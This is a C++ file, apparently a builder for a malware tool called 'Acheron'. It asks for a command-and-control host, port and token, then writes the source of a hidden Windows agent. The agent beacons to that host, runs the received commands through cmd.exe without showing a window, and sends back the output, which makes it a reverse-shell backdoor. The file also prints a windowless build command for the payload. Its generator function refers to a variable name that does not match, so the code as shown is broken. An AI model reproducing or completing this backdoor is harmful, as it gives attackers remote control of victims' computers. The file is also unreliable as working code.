#include <iostream>
#include <fstream>
#include <string>
#include <sstream>
#include <vector>
#include <random>
#include <iomanip>

struct BuilderConfig {
    std::string listenerHost;
    int listenerPort;
    int validationToken;
    std::string finalFilename;
};

void PrintGeneratorBanner() {
    std::cout << "==================================================\n";
    std::cout << "        Acheron Native Infrastructure Builder     \n";
    std::cout << "==================================================\n";
}

bool ExportPayloadToDisk(const std::string& filename, const std::string& sourceContent) {
    std::ofstream outputStream(filename);
    if (!outputStream.is_open()) {
        std::cerr << "[-] System Error: Unable to open file stream context on disk.\n";
        return false;
    }
    outputStream << sourceContent;
    outputStream.close();
    return true;
}

std::string ConstructTargetAgentSource(const BuilderConfig& config) {
    std::stringstream sourceBuilder;
    
    sourceBuilder 
        << "#ifndef WIN32_LEAN_AND_MEAN\n#define WIN32_LEAN_AND_MEAN\n#endif\n"
        << "#include <windows.h>\n#include <winsock2.h>\n#include <ws2tcpip.h>\n"
        << "#include <string>\n#include <vector>\n"
        << "#pragma comment(lib, \"Ws2_32.lib\")\n\n"
        << "constexpr char    C2_HOST[]  = \"" << config.listenerHost << "\";\n"
        << "constexpr int     C2_PORT  = " << config.listenerPort << ";\n"
        << "constexpr int     C2_TOKEN = " << config.validationToken << ";\n\n"
        << "#pragma pack(push, 1)\n"
        << "struct NetworkPacketHeader { uint32_t id, op, len, chk; };\n"
        << "#pragma pack(pop)\n\n"
        << "std::string ExecuteSystemProcess(const std::string& commandLineString) {\n"
        << "    std::string internalOutputBuffer = \"\"; HANDLE hReadPipe, hWritePipe;\n"
        << "    SECURITY_ATTRIBUTES securitySettings = {sizeof(securitySettings), NULL, TRUE};\n"
        << "    if(!CreatePipe(&hReadPipe, &hWritePipe, &securitySettings, 0)) return \"[-] Pipe Generation Error\";\n"
        << "    STARTUPINFOA startupDetails = {sizeof(startupDetails)}; PROCESS_INFORMATION processMetrics = {0};\n"
        << "    startupDetails.dwFlags = STARTF_USESHOWWINDOW | STARTF_USESTDHANDLES; startupDetails.wShowWindow = SW_HIDE;\n"
        << "    startupDetails.hStdOutput = hWritePipe; startupDetails.hStdError = hWritePipe;\n"
        << "    std::string shellWrapper = \"cmd.exe /c \" + commandLineString;\n"
        << "    std::vector<char> mutableBuffer(shellWrapper.begin(), shellWrapper.end()); mutableBuffer.push_back('\\0');\n"
        << "    if(CreateProcessA(NULL, mutableBuffer.data(), NULL, NULL, TRUE, CREATE_NO_WINDOW, NULL, NULL, &startupDetails, &processMetrics)) {\n"
        << "        CloseHandle(hWritePipe); char characterBuffer; DWORD readBytesWindowCounter;\n"
        << "        while(ReadFile(hReadPipe, &characterBuffer, 1, &readBytesWindowCounter, NULL) && readBytesWindowCounter > 0) internalOutputBuffer += characterBuffer;\n"
        << "        CloseHandle(processMetrics.hProcess); CloseHandle(processMetrics.hThread);\n"
        << "    } else { CloseHandle(hWritePipe); internalOutputBuffer = \"[-] Execution Pipeline Error\"; }\n"
        << "    CloseHandle(hReadPipe); return internalOutputBuffer;\n"
        << "}\n\n"
        << "int main() {\n"
        << "    FreeConsole(); WSADATA localWsaDataStructure;\n"
        << "    if(WSAStartup(MAKEWORD(2,2), &localWsaDataStructure) != 0) return 1;\n"
        << "    while(true) {\n"
        << "        SOCKET transmissionSocket = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);\n"
        << "        sockaddr_in routingAddressConfiguration = {0}; routingAddressConfiguration.sin_family = AF_INET;\n"
        << "        routingAddressConfiguration.sin_port = htons(C2_PORT); inet_pton(AF_INET, C2_HOST, &routingAddressConfiguration.sin_addr);\n"
        << "        if(connect(transmissionSocket, (SOCKADDR*)&routingAddressConfiguration, sizeof(routingAddressConfiguration)) != SOCKET_ERROR) {\n"
        << "            NetworkPacketHeader initializationHandshake = {static_cast<uint32_t>(C2_TOKEN), 100, 0, 0};\n"
        << "            send(transmissionSocket, (char*)&initializationHandshake, sizeof(NetworkPacketHeader), 0);\n"
        << "            while(true) {\n"
        << "                NetworkPacketHeader trackingHeader = {0};\n"
        << "                int recvStatusMetric = recv(transmissionSocket, (char*)&trackingHeader, sizeof(NetworkPacketHeader), 0);\n"
        << "                if(recvStatusMetric <= 0) break;\n"
        << "                std::vector<char> processingArgumentsAllocation(trackingHeader.len + 1, 0);\n"
        << "                if(trackingHeader.len > 0) recv(transmissionSocket, processingArgumentsAllocation.data(), trackingHeader.len, 0);\n"
        << "                std::string argumentStringData(processingArgumentsAllocation.begin(), processingArgumentsAllocation.begin() + trackingHeader.len);\n"
        << "                std::string processedOutputReport = \"\";\n"
        << "                if(trackingHeader.op == 101) processedOutputReport = ExecuteSystemProcess(argumentStringData);\n"
        << "                else if(trackingHeader.op == 102) processedOutputReport = \"Acheron Native Code Execution Node Active.\";\n"
        << "                uint32_t verificationChecksum = 0; for(char rawByte : processedOutputReport) verificationChecksum += static_cast<uint8_t>(rawByte);\n"
        << "                NetworkPacketHeader transactionalResponseHeader = {static_cast<uint32_t>(C2_TOKEN), trackingHeader.op, static_cast<uint32_t>(processedOutputReport.length()), verificationChecksum & 0xFFFFFFFF};\n"
        << "                send(transmissionSocket, (char*)&transactionalResponseHeader, sizeof(NetworkPacketHeader), 0);\n"
        << "                if(!processedOutputReport.empty()) send(transmissionSocket, processedOutputReport.c_str(), processedOutputReport.length(), 0);\n"
        << "            }\n"
        << "        }\n"
        << "        closesocket(transmissionSocket); Sleep(15000);\n"
        << "    }\n"
        << "    WSACleanup(); return 0;\n"
        << "}\n";

    return sourceBuffer.str();
}

bool VerifyNetworkSettings(const BuilderConfig& config) {
    if (config.listenerHost.empty()) {
        std::cerr << "[-] Validation Error: Ingress IP address configuration tracking cannot be empty.\n";
        return false;
    }
    if (config.listenerPort <= 0 || config.listenerPort > 65535) {
        std::cerr << "[-] Validation Error: Network port configuration range assignment is invalid.\n";
        return false;
    }
    if (config.validationToken < 100000 || config.validationToken > 999999) {
        std::cerr << "[-] Validation Error: Session token assignment must be a valid 6-digit identifier.\n";
        return false;
    }
    return true;
}

int main() {
    PrintGeneratorBanner();
    BuilderConfig currentRunConfig;

    std::cout << "[+] Specify Core Listener Destination IP/Domain: ";
    std::cin >> currentRunConfig.listenerHost;
    
    std::cout << "[+] Specify Listening Routing Port: ";
    std::cin >> currentRunConfig.listenerPort;
    
    std::cout << "[+] Assign Unique 6-Digit Verification Token: ";
    std::cin >> currentRunConfig.validationToken;
    
    std::cout << "[+] Target Output Source Filename (e.g., node.cpp): ";
    std::cin >> currentRunConfig.finalFilename;
    std::cout << "\n";

    std::cout << "[*] Running comprehensive configuration profile analysis...\n";
    if (!VerifyNetworkSettings(currentRunConfig)) {
        std::cerr << "[-] Compilation aborted: Profile properties failed standard validation routines.\n";
        return 1;
    }

    std::cout << "[*] Processing template maps. Injecting deployment arrays...\n";
    std::string completedAgentSource = ConstructTargetAgentSource(currentRunConfig);

    std::cout << "[*] Transporting structural binary instructions onto local disk assets...\n";
    if (ExportPayloadToDisk(currentRunConfig.finalFilename, completedAgentSource)) {
        std::cout << "[++] Success: Isolated agent file created at -> " << currentRunConfig.finalFilename << "\n";
        std::cout << "[*] Cross-platform build layout syntax rule:\n";
        std::cout << "    x86_64-w64-mingw32-g++ " << currentRunConfig.finalFilename << " -o acheron_payload.exe -lws2_32 -s -O2 -mwindows\n";
    } else {
        std::cerr << "[-] Structural Failure: Operating system blocked file mapping allocation commands.\n";
        return 1;
    }

    return 0;
}
